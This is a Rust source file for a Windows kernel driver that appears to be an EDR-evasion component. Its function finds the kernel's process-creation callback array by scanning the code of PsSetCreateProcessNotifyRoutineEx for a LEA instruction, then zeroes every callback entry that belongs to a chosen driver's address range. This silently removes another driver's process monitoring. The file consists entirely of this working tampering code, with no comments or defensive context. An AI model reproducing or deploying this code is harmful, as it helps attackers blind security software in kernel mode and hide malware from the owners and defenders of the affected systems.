#![allow(unused_unsafe)]
#![allow(dead_code)]
#![allow(non_snake_case)]
use core::{ffi::c_void, ptr};
use wdk_sys::{ntddk::MmGetSystemRoutineAddress, UNICODE_STRING};

#[inline(always)]
fn is_kernel_data(addr: *const u8) -> bool {
    let v = addr as usize;
    v >= 0xFFFF_8000_0000_0000 && v & 0x7 == 0
}

pub unsafe fn remove_process_callbacks(
    driver_start: *mut c_void,
    driver_end: *mut c_void,
) -> Result<(), ()> {
    if driver_start.is_null() || driver_end.is_null() || driver_start >= driver_end {
        return Err(());
    }
    let name = "PsSetCreateProcessNotifyRoutineEx";
    let mut name_buf = [0u16; 64];
    for (i, c) in name.encode_utf16().enumerate() {
        if i < 64 {
            name_buf[i] = c;
        }
    }
    let mut unicode = UNICODE_STRING {
        Length: (name.len() * 2) as u16,
        MaximumLength: ((name.len() + 1) * 2) as u16,
        Buffer: name_buf.as_mut_ptr(),
    };
    let func = unsafe { MmGetSystemRoutineAddress(&mut unicode) } as *const u8;
    if func.is_null() {
        return Err(());
    }
    let mut array: *mut u64 = ptr::null_mut();
    let mut first_candidate: *mut u64 = ptr::null_mut();
    for i in 0..256usize {
        let b = unsafe { core::slice::from_raw_parts(func.add(i), 16) };
        if b[0] == 0x48 && b[1] == 0x8D && b[2] == 0x0D {
            let disp = unsafe { core::ptr::read_unaligned(func.add(i + 3) as *const i32) };
            let addr = unsafe { func.add(i + 7) as isize + disp as isize } as *mut u64;
            if first_candidate.is_null() {
                first_candidate = addr;
            }
            let mut has_call = false;
            for j in 7..16usize {
                if b[j] == 0xE8 {
                    has_call = true;
                    break;
                }
            }
            if !has_call || !is_kernel_data(addr as *const u8) {
                continue;
            }
            let mut non_zero = 0usize;
            for k in 0..64usize {
                if unsafe { *addr.add(k) } != 0 {
                    non_zero += 1;
                }
            }
            if non_zero == 0 {
                continue;
            }
            array = addr;
            break;
        }
    }
    if array.is_null() {
        array = first_candidate;
    }
    if array.is_null() {
        return Err(());
    }
    let mut cleared = 0usize;
    for i in 0..64usize {
        let slot = unsafe { array.add(i) };
        let val = unsafe { *slot } & !0xF;
        if val == 0 {
            continue;
        }
        let cb = val as *mut c_void;
        if cb >= driver_start && cb < driver_end {
            unsafe { *slot = 0 };
            cleared += 1;
        }
    }
    if cleared == 0 {
        return Err(());
    }
    Ok(())
}